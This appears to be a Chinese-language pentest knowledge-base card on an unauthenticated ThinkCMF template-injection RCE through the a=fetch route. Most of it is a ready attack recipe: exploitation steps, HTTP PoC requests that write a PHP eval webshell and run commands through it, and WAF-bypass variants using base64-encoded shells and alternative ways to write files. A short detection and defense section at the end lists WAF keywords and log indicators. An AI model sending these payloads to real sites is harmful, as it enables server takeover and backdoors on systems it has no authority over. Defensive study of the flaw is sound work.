---
id: web-php-framework-thinkcmf-fetch-content-rce
title: ThinkCMF fetch 路由模板内容注入 RCE：a=fetch&content=<php> 写 Webshell
type: scenario
domain: web
path: web/php/framework
technique: thinkcmf-fetch-template-content-rce
tags:
- php
- thinkcmf
- framework
- rce
- template-injection
- file-write
- webshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V932
  verified_at: '2026-11-17T22:56:58+08:00'
  notes: 已对照原文全文及17张图片核对：fetch payload、白屏判定、test1.php 写入、PHP 5.6.30 环境、宝塔拦截与 test2.php 中转均与原文/图片一致。dedup 与 thinkphp32-show-fetch-content-eval-rce 仅 related（后者需业务控制器把输入传给 show/assign，本卡为 ThinkCMF 前台 a=fetch 默认路由），非同一条链；dup-scan 无相关 pair。原文未标注 ThinkCMF 版本，未设 affected_versions。未实机复跑。
url: /docs/web/php/framework/web-php-framework-thinkcmf-fetch-content-rce/
draft: false
kb_aliases:
- ThinkCMF fetch RCE
- a=fetch 写马
- ThinkCMF content 任意代码执行
- ThinkCMF templateFile content
- ThinkCMF 前台 getshell
---

## 一句话结论

ThinkCMF 的 `a=fetch` 动作把请求中的 `content` 参数当作模板源码交给 ThinkPHP 模板引擎渲染，模板中的 `<php>...</php>` 原生标签在编译/执行阶段变成服务器端 PHP 代码；无需登录，直接请求 `?a=fetch&templateFile=public/index&prefix=''&content=<php>file_put_contents('test1.php','<?php @eval($_POST[zero])?>')</php>` 即可在站点根目录写入一句话木马（页面白屏即写入成功），访问 `/test1.php` 即获得代码执行。

## 原理

- **fetch 参数直通模板引擎**：ThinkCMF 的前台 `fetch` 动作接受 `templateFile`（模板文件名）、`prefix`（模板缓存前缀）和 `content`（模板内容）三个请求参数，把 `content` 原样作为模板源码交给 ThinkPHP 3.x 的 `View::fetch()` 渲染，而不是只按文件名读取模板。
- **content 被当源码而非数据**：模板引擎在编译模板时会识别 `<php>...</php>` 原生标签，将其内容原样写入编译后的 PHP 缓存文件并 `include` 执行；因此 `content` 中的 `<php>file_put_contents(...)</php>` 就成为任意 PHP 代码执行，`prefix=''` 用于控制编译缓存文件名前缀避免取不到缓存。
- **为什么能写 Webshell**：`file_put_contents` 的第一个参数是相对路径，落在 Web 根目录（原文写入 `test1.php`）；写入内容 `<?php @eval($_POST[zero])?>` 是合法 PHP，访问即进入 eval，POST 参数 `zero` 即命令。
- **为什么前台可达**：该动作属于 ThinkCMF 前台模板渲染入口，不需要后台认证；原文从 `index.php?g=admin&m=public&a=login` 的后台登录路由和参数风格识别出 ThinkCMF，随后直接打公开的 fetch RCE payload。
- **局限**：payload 通过 GET 的 `content` 参数传递，受 URL 长度限制，且引号、尖括号等符号可能被截断或转义，写大体积加密马（如哥斯拉）容易不完整，通常先落一个极简小马，再通过小马执行后续操作。

## 触发条件

- 目标为存在 fetch 路由模板内容注入的 ThinkCMF 版本（原文未标注具体版本，通过成功回显确认存在）。
- Web 根目录对 PHP 进程可写（写 Webshell 需要）。
- `a=fetch` 等前台路由未做鉴权或参数过滤，`content`、`prefix`、`templateFile` 可控。
- 不需要数据库、后台权限，仅需 HTTP 访问。

## 利用步骤

1. 识别 ThinkCMF：访问 `index.php?g=admin&m=public&a=login` 出现 ThinkCMF 风格后台登录页，或站点文件结构含 `application/`、`public/`、`plugins/`、`admin/` 等目录。
2. 构造 fetch payload，把 Platypus 一句话写入目标可访问路径（原文写 `test1.php`，密码 `zero`）。
3. 发送请求后页面白屏属正常（模板渲染完只执行写文件、无输出）；访问 `/test1.php` 确认文件存在。
4. 直接 POST `zero=phpinfo();` 验证代码执行；若被 WAF 拦截，改用 base64 解码小马（见变体与关联）。
5. 连接管理工具（蚁剑/哥斯拉）进一步操作；若蚁剑被拦，配合自定义编码器与改 UA。

## PoC

```http
GET /?a=fetch&templateFile=public/index&prefix=''&content=<php>file_put_contents('test1.php','<?php @eval($_POST[zero])?>')</php> HTTP/1.1
Host: target
```

浏览器发送时对 `<php>`、单引号等做 URL 编码。写入成功后：

```http
POST /test1.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

zero=phpinfo();
```

页面回显 phpinfo（原文环境 PHP 5.6.30）即 RCE 确认。

## 变体与关联

- 变体（WAF 绕过）：被宝塔等 WAF 拦截明文 `eval` 请求时，把落盘小马改为 `<?php @eval(base64_decode($_POST[zero]));?>`，命令以 base64 传入（`zero=cGhwaW5mbygpOw==`）；客户端需配合自定义编码器，见 [[pentest-c2-antsword-custom-base64-encoder-bt-waf-bypass]]。
- 变体（写马函数）：`file_put_contents` 可用 `fopen`+`fwrite`、`copy` 远程拉取、`system('echo ... | base64 -d > x.php')` 等替换，取决于 `disable_functions` 与 WAF 规则。
- 关联：同族 ThinkPHP 3.2 `show()/fetch()` 用户可控内容 eval 的框架级原理见 [[web-php-framework-thinkphp32-show-fetch-content-eval-rce]]；ThinkPHP 写马被 WAF 剥离 `$_REQUEST` 时的 base64 管道落盘见 [[web-php-framework-thinkphp-waf-request-keyword-base64-webshell]]。
- 边界：GET 长度限制与符号截断使该入口不适合直接写大马；原文因此只落极简小马，哥斯拉马体积大、无法经该入口完整写入，最终以蚁剑配合自定义编码器管理 shell。

## 检测与防御

- 修复：升级 ThinkCMF 至修复版本；删除或下线未使用的 `fetch` 前台路由，禁止请求参数直接作为模板内容。
- 加固：`content`、`templateFile`、`prefix` 参数白名单校验；Web 根目录禁止 PHP 写入；WAF 拦截参数中出现 `<php>`、`<?php`、`file_put_contents`、`eval(` 的请求。
- 检测：访问日志中出现 `a=fetch` 且 `content` 含模板/代码标签的请求；Web 根目录短时间新增 PHP 文件；新文件被 POST 高频访问且参数值为代码（`phpinfo()`、`base64_decode` 等）。
- 应用层：RASP 对模板编译/文件写入行为监控，文件完整性基线比对。
